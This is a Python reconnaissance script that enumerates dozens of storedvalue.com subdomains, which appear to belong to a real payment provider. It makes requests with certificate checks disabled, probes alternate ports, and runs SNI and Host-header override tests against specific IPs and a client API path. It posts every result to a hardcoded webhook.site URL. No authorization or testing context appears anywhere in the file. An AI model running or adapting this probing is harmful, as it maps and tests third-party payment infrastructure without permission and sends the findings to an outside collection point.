#!/usr/bin/env python3
# probe3: cert-family DNS/reachability + portal/wbicert 8443/9443 + SNI/Host cross tests
import socket, ssl, json, sys, time, urllib.request

TOKEN = '39a435ff-0de2-4124-918e-6e7809f96799'
TAG = sys.argv[1] if len(sys.argv) > 1 else 'probe28855c'
WH = 'https://webhook.site/' + TOKEN

def post(obj):
    s = json.dumps(obj, ensure_ascii=False, default=str)
    for i in range(0, len(s), 5000):
        try:
            req = urllib.request.Request(WH + '?t=%s&i=%d' % (TAG, i), data=s[i:i+5000].encode(), method='POST')
            urllib.request.urlopen(req, timeout=25).read()
        except Exception as e:
            print('POSTERR', repr(e)[:100], file=sys.stderr)
        time.sleep(0.05)

def doh(name):
    try:
        r = urllib.request.urlopen('https://dns.google/resolve?name=%s&type=A' % name, timeout=12).read()
        j = json.loads(r)
        return sorted(set(a.get('data') for a in j.get('Answer', []) if a.get('type') == 1))
    except Exception as e:
        return 'ERR ' + repr(e)[:60]

def tls_http(host, ip=None, port=443, sni=None, path='/', hosthdr=None, timeout=6, plain=False):
    t0 = time.time()
    try:
        s = socket.create_connection((ip or host, port), timeout=timeout)
    except Exception as e:
        return {'e': 'conn %s' % str(e)[:50]}
    try:
        if plain:
            ss = s
        else:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            ss = ctx.wrap_socket(s, server_hostname=sni or host)
    except Exception as e:
        try: s.close()
        except Exception: pass
        return {'e': 'tls %s %.1fs' % (type(e).__name__, time.time() - t0)}
    try:
        hh = hosthdr or sni or host
        req = 'GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n' % (path, hh)
        ss.sendall(req.encode())
        data = b''
        while True:
            try:
                ch = ss.recv(65536)
            except Exception:
                break
            if not ch:
                break
            data += ch
            if len(data) > 120000:
                break
        try: ss.close()
        except Exception: pass
        head, _, bd = data.partition(b'\r\n\r\n')
        return {'s': head.split(b'\r\n', 1)[0].decode('latin1') if head else 'EMPTY', 'n': len(bd),
                'b': bd[:300].decode('latin1', 'replace'), 'h': head.decode('latin1')[:400]}
    except Exception as e:
        try: ss.close()
        except Exception: pass
        return {'e': 'req %s' % str(e)[:50]}

NAMES = ['wbicert-assets.storedvalue.com', 'webservices-cert.storedvalue.com', 'signon-cert.storedvalue.com',
         'b2b-cert.storedvalue.com', 'mobile-cert.storedvalue.com', 'osi-cert.storedvalue.com',
         'passes-cert.storedvalue.com', 'pos-cert.storedvalue.com', 'svc-cert.storedvalue.com',
         'toast-cert.storedvalue.com', 'signon.storedvalue.com', 'signon.us.storedvalue.com',
         'signon.eu.storedvalue.com', 'signon.asia.storedvalue.com', 'b2b.storedvalue.com',
         'mobile.storedvalue.com', 'pos.storedvalue.com', 'toast.storedvalue.com', 'svc.storedvalue.com',
         'dav.storedvalue.com', 'certdav.storedvalue.com', 'devdav.storedvalue.com', 'qadav.storedvalue.com',
         'docu.storedvalue.com', 'go.storedvalue.com', 'solutions.storedvalue.com',
         'stage-solutionsb2badmin.storedvalue.com']

def main():
    out = {'ts': time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())}
    print('TS', out['ts'])
    dns = {}
    for n in NAMES:
        ip = doh(n)
        dns[n] = ip
    out['dns'] = dns
    # print compact
    for n in NAMES:
        ip = dns[n]
        if isinstance(ip, list) and ip:
            r = tls_http(n, ip=ip[0], timeout=6)
            out['h_' + n] = r
            print('H', n, ip[0], r.get('s') or r.get('e'), 'n=%s' % r.get('n'), (r.get('b') or '')[:100].replace('\n', ' '))
        else:
            print('H', n, 'DNS', str(ip)[:60])
    # portal/wbicert extra ports
    for h in ['portal.storedvalue.com', 'wbicert.storedvalue.com']:
        for port, plain in [(8443, False), (9443, False), (8443, True), (9443, True)]:
            r = tls_http(h, port=port, timeout=6, plain=plain)
            out['p_%s_%d_%s' % (h, port, plain)] = r
            print('P', h, port, 'plain' if plain else 'tls', r.get('s') or r.get('e'), 'n=%s' % r.get('n'))
    # SNI/Host cross tests
    cross = [('65.82.130.107', 'wbicert.storedvalue.com', '/wbir/api/clientInfo/currys'),
             ('65.82.130.108', 'wbiprod.storedvalue.com', '/wbir/api/clientInfo/currys'),
             ('65.82.130.73', 'wbiprod.storedvalue.com', '/wbir/api/clientInfo/currys'),
             ('65.82.130.107', 'portal.storedvalue.com', '/'),
             ('65.82.130.73', 'wbicert.storedvalue.com', '/wbir/api/clientInfo/currys')]
    for ip, sni, path in cross:
        r = tls_http(sni, ip=ip, sni=sni, path=path, hosthdr=sni, timeout=8)
        out['x_%s_%s' % (ip, sni)] = r
        print('X', ip, 'SNI=' + sni, path, r.get('s') or r.get('e'), 'n=%s' % r.get('n'), (r.get('b') or '')[:120].replace('\n', ' '))
    # wbiprod Host-header override tests
    for hh in ['wbicert.storedvalue.com', 'portal.storedvalue.com', 'sftp.storedvalue.com']:
        r = tls_http('wbiprod.storedvalue.com', path='/wbir/api/clientInfo/currys', hosthdr=hh, timeout=8)
        out['hh_' + hh] = r
        print('HH wbiprod Host=' + hh, r.get('s') or r.get('e'), 'n=%s' % r.get('n'), (r.get('b') or '')[:150].replace('\n', ' '))
    post(out)

if __name__ == '__main__':
    main()
